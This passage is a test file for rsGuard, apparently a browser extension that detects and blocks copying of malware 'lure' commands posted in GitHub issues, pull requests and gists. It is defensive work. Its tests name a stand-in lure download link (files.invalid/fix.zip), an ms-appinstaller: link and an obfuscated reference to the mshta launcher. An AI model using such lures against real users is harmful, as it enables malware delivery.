  is('address as numbers', { level: 'suspicious', copy: true, works: ['#odd'] });
  assert.equal(seen['address as numbers and a line break'].level, 'suspicious');
  assert.equal(seen['numbers behind the host'].level, null);
  assert.equal(seen['harmless gist file'].level, null);
});
page('lines that are no paragraphs of their own are kept apart', () => {
  for (const name of ['lines in a code block', 'lines in short code', 'text around a ruler', 'text below a caption']) assert.equal(seen[name].level, 'suspicious', name);
  for (const name of ['steps in a list', 'quote of two lines', 'address with the shell behind it']) assert.ok(['suspicious', 'malicious'].includes(seen[name].level), name);
  assert.equal(seen['address with an odd ending'].level, null);
});
page('a command cannot be dragged out of a lure either', () => {
  assert.deepEqual(seen.dragText, [false, 'rsguard-banner']);
  assert.deepEqual(seen.dragOther, [true, true], 'other text, and a link while the lure is selected');
});
page('an issue that only shows a command is not called malware', () => {
  assert.equal(seen['issue that complains'].level, 'suspicious');
  assert.equal(seen['pull request that complains'].level, 'suspicious');
  assert.equal(seen['comment without a word'].level, 'malicious');
});
page('a command that somebody quotes or warns about can be read, but not copied', () => {
  for (const name of ['quoted lure', 'mail with a lure', 'question about a lure']) is(name, { ...blocked, level: 'suspicious' });
  is('marks inside of code', blocked);
});
page('a post that the reader is writing gets no banner', () => { is('own draft', { level: null, copy: true, works: [] }); });
page('a README only gets a banner in a clear case', () => {
  for (const name of ['file with an odd link', 'README of a folder']) is(name, { level: null, copy: true, works: [] });
  is('file with a lure', blocked);
});
page('leave to copy is for one text only', () => {
  is('allowed', { level: 'malicious', copy: true, works: ['#copy'] });
  is('edited', blocked);
  is('redrawn', blocked);
  assert.equal(seen.all, false);
});
page('a build of the project itself gets no banner', () => {
  is('build of another project', { level: 'suspicious', copy: true, works: [] });
  is('build of this project', { level: null, copy: true, works: [] });
  assert.equal(seen.gist, 1, 'a gist belongs to no project');
});
page('the banner gives the reasons and says if copying is allowed', () => {
  assert.deepEqual(seen.reasons, analyze(un(`Had the exact same error, this fixed it for me:\n\`\`\`\n${CMD}\n\`\`\``), { repo: 'acme/app' }).signals.map((s) => s.text));
  const closed = ['Copying from this post is blocked. Allow copying anyway', true, true, true];
  const open = ['Copying is allowed for this post.', false, false, true];
  assert.deepEqual(seen.foot, [closed, open, open, 1, closed, 1]);
});
page('a banner follows its post', () => {
  assert.deepEqual(seen.fixed, [0, 'markdown-body'], 'the post was corrected');
  assert.equal(seen.kept, true, 'something else changed');
  assert.deepEqual(seen.offPage, [0, 0]);
  assert.deepEqual(seen.attributes, [0, 1, 2]);
  assert.deepEqual(seen.longThread, [1, true]);
  assert.deepEqual(seen.settings, [0, 1]);
});
page('a post is read at the latest when somebody copies from it', () => { assert.deepEqual(seen.atOnce, [false, [], 1]); });
page('only a selection with text of a bad post is stopped', () => { assert.deepEqual([seen.behind, seen.empty, ...seen.beside], [true, true, true, true]); });
page('every kind of paragraph is kept apart from the next', () => { assert.deepEqual(seen.kinds, ['span']); });
page('a title that stands alone is followed like a post', () => {
  // copied, the text next to it, drawn again, another one, copying allowed, and corrected
  assert.deepEqual(seen.head, [false, true, 1, 1, true, 0, true]);
  const mark = ['r12 rsGuard: looks like malware'];
  assert.deepEqual(seen.list, [mark, mark, mark, [], true]);
});
page('only the keys for the menu of a link ask, and only once', () => {
  assert.deepEqual(seen.menuKeys, [1, 0, 0]);
  assert.deepEqual(seen.menuAfter, [false, 0, false, 1]);
  assert.deepEqual(seen.dragWord, [false, 1]);
});
page('the title is part of the first post', () => {
  is('issue title', blocked);
  is('waves above an archive', blocked);
  is('title that begins like a code block', blocked);
  is('discussion title', blocked);
  is('pull request title', blocked);
  assert.equal(seen.titleCopy, false);
  assert.deepEqual(seen.stickyCopy, [false, false]);
  assert.deepEqual(seen.twoTitles, [true, false]);
});
page('a link in a lure asks first, also after copying was allowed', () => {
  is('links', { ...blocked, works: ['#user'], asked: 1 });
  is('link to a thread', { ...blocked, works: ['#ref'] });
  is('links that GitHub made', { ...blocked, works: ['#team', '#commit', '#note'] });
  // asked once, with an address that is cut, and with its kind when it leads to a program
  assert.deepEqual(seen.where, [[1, 'It leads to files.invalid', 303], [1, 'It leads to ms-appinstaller:', 47]]);
  is('harmless links', { level: null, copy: true, works: ['#zip'] });
  assert.deepEqual([seen.middle, seen.right], [false, true]);
  assert.deepEqual(seen.stayed, [0, 0]);
  assert.deepEqual(seen.went, [['https://files.invalid/fix.zip', '_blank', 'noopener,noreferrer']]);
});
page('a screen reader hears what happened', () => {
  assert.match(seen.focus, /^rsGuard: This looks like malware.*Copying from this post is blocked\.$/);
  assert.match(seen.allowedFocus, /Copying is allowed/);
  assert.deepEqual([seen.dialog.role, seen.dialog.focus], ['alertdialog', 'Stay here']);
  assert.match(seen.dialog.name, /looks like malware/);
  assert.match(seen.dialog.says, /It leads to files\.invalid\..*https:\/\/files\.invalid\/fix\.zip$/);
  assert.match(seen.comment.title, /^rsGuard This/);
});
page('a title is checked where the post itself is not shown', () => {
  for (const name of ['files of a pull request', 'files of a pull request without a header']) is(name, blocked);
  is('harmless files of a pull request', { level: null, copy: true, works: [] });
  // r1 is the thread that this page is about
  // r7 is a link to a comment, and r8 is in a post that has a warning of its own
  const marked = (...rows) => [...rows.map((x) => `${x} rsGuard: looks like malware`), 'r6 rsGuard: check this first'];
  assert.deepEqual(seen.rows, marked('r2', 'r4', 'r5'));
  assert.deepEqual(seen.rowsLater, marked('r4', 'r5'));
  assert.deepEqual(seen.moved, ['markdown-body rsguard-blocked rsguard-links'], 'one banner, in the post');
  assert.deepEqual(seen.movedBack, ['PageHeader'], 'one banner, below the title');
});
page('the menu of the right button and dragging ask too, and the link has a sign', () => {
  assert.deepEqual([seen.menu, seen.menuAsked, seen.drag], [false, 1, false]);
  assert.match(seen.sign[0], /\u26a0/);
  assert.equal(seen.sign[1], 'none');
});
page('Shift and the right button ask as well, and the menu gets no address', () => {
  // only the first and, on a Mac, the last open a menu that no page hears of, and the address stays away for a moment
  assert.deepEqual(seen.early, [[1, false], [0, true], [0, true], [1, false]]);
  assert.equal(seen.back, 'https://files.invalid/fix.zip');
  assert.equal(seen.key, 1);
});
page('copying a marked title asks, copying next to it does not', () => {
  const asks = 'You are copying a title that looks like malware';
  assert.deepEqual(seen.rowCopy, [[false, asks], [false, asks], [true, null], [true, null]]);
  assert.deepEqual(seen.before, [true, null], 'a selection that ends where a bad post begins');
});
test('the folder that people load has eight files, asks for no rights and sends nothing', () => {
  assert.deepEqual(readdirSync(new URL('../extension/', import.meta.url)).sort(), ['LICENSE', 'NOTICE', 'content.css', 'content.js', 'engine.js', 'icon128.png', 'icon48.png', 'manifest.json']);
  const { content_scripts: [script, ...others], ...manifest } = JSON.parse(read('manifest.json'));
  assert.deepEqual(Object.keys(manifest).filter((k) => /permissions|background|web_accessible|externally|action/.test(k)), []);
  assert.deepEqual([script.matches, others], [['https://github.com/*', 'https://gist.github.com/*'], []]);
  assert.deepEqual([script.js, script.css], [['engine.js', 'content.js'], ['content.css']]);
  assert.doesNotMatch(read('content.js'), /\b(?:fetch|XMLHttpRequest|WebSocket|EventSource|sendBeacon|localStorage|sessionStorage|indexedDB|cookie|chrome|browser)\b[.(]|\b(?:inner|outer)HTML\b|\binsertAdjacentHTML\b/);
});
test('the extension stays away from the sign-in pages, and from no other page', () => {
  const [{ matches, exclude_matches }] = JSON.parse(read('manifest.json')).content_scripts;
  // the browser compares such a pattern with the address and what stands behind the ?, and only the * has a meaning
  const fits = (list, url) => list.some((p) => new RegExp(`^${p.split('*').map((x) => x.replace(/[.?/\\]/g, '\\$&')).join('.*')}$`).test(url));
  const runs = (path) => fits(matches, `https://github.com${path}`) && !fits(exclude_matches, `https://github.com${path}`);
  for (const path of ['/login', '/login?return_to=%2Facme%2Fapp', '/login/device', '/login/oauth/authorize?client_id=1']) assert.ok(!runs(path), path);
  // these are accounts
  for (const path of ['/login-tools/app/issues/1', '/logins/app', '/loginapp', '/login.app/x?tab=readme', '/acme/login/issues/1', '/acme/app/issues/1']) assert.ok(runs(path), path);
});
test('the page to try the extension on is a lure, and its source can not be copied into a terminal', () => {
  const text = readFileSync(new URL('../docs/try-extension.md', import.meta.url), 'utf8');
  assert.equal(verdict(analyze(text)), 'malicious');
  assert.doesNotMatch(text, new RegExp(un('msh¦ta')));
});
